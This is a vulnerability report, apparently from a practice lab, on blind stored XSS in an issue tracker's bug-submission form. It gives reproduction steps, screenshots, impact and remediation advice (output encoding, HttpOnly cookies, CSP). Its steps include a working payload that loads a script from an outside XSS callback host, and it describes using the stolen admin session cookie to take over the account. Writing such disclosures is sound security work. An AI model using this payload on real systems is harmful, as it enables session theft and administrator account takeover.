## Blind XSS - IssuePilot Bug Tracker

## Description
**Affected URL:** `https://issuepilot.pwnedbox.site/`

A blind stored Cross-Site Scripting (XSS) vulnerability exists in the "Submit a Bug" feature of the application. User input submitted through the bug report fields is stored server-side without sanitization and rendered back unencoded when an administrator views the submitted bug report in the admin panel. Because the attacker cannot directly observe the execution (it only fires in a privileged user's browser), an out-of-band XSS callback service was used to confirm execution, and the captured session cookie demonstrates full account takeover.

This is a security issue because the injected script is persisted in the bug report data and executes in the administrator's browser context, with the administrator's session privileges, when the report is viewed, without the attacker needing visibility into the admin panel.

## Steps to Reproduce
1. Open `https://issuepilot.pwnedbox.site/` and open the "Submit a Bug" option.
2. Enter the payload `'"><script src=https://xss.report/c/navi></script>` into all available fields of the bug submission form and submit.
3. Log in to the lab's admin interface.
4. Open the submitted bug report and inspect the page source code.
5. Observe that the stored payload executes in the administrator's browser, loading the external script from the XSS callback domain.
6. Check the XSS callback dashboard (xss.report) and confirm that a callback was captured, including the administrator's session cookie.
7. Use the captured session cookie to authenticate as the administrator, confirming full account takeover.

## POC

Step 1: Submit the bug report with payload `'"><script src=https://xss.report/c/navi></script>` in all available fields.

<img width="1918" height="1065" alt="image" src="https://github.com/user-attachments/assets/4cc56f0c-323a-40fe-8a66-8e5873ad2eb9" />

Step 2: Log in to the admin panel, open the submitted bug, and inspect the source code.

<img width="959" height="406" alt="image" src="https://github.com/user-attachments/assets/1b098d70-7052-461b-9525-25108e16c51f" />

Step 3: Check the XSS callback dashboard for the captured request and session cookie.

<img width="959" height="401" alt="image" src="https://github.com/user-attachments/assets/84129a95-5904-44dd-8393-f4ee473e00b7" />

<img width="1917" height="1044" alt="image" src="https://github.com/user-attachments/assets/22864630-fa73-48a4-bd9e-e84cc0b8301a" />

Use the captured cookie to access the admin account.

**Result:** The unsanitized payload is stored server-side and executes when viewed by the administrator, loading the external script, capturing the admin's session cookie, and allowing full admin account takeover using that cookie, confirming blind stored XSS.

## Impact
1. Attacker-controlled script executes in the administrator's browser session.
2. Admin session cookie is captured, enabling full account takeover.
3. Attacker gains complete control of the administrator's account and privileges.
4. Attacker gains visibility into privileged admin panel content/actions via the callback.
5. The attacker can pivot to further attacks using the compromised admin session.

## Remediation
1. Apply output encoding to all bug report fields wherever they are rendered, especially in the admin panel.
2. Sanitize and validate input server-side before storing it, rejecting HTML/script content.
3. Set `HttpOnly`, `Secure`, and `SameSite` flags on session cookies to prevent cookie theft via XSS.
4. Enforce a strict CSP to block loading of external scripts and inline script execution.
5. Treat all user-submitted content as untrusted, including in internal/admin-only views.
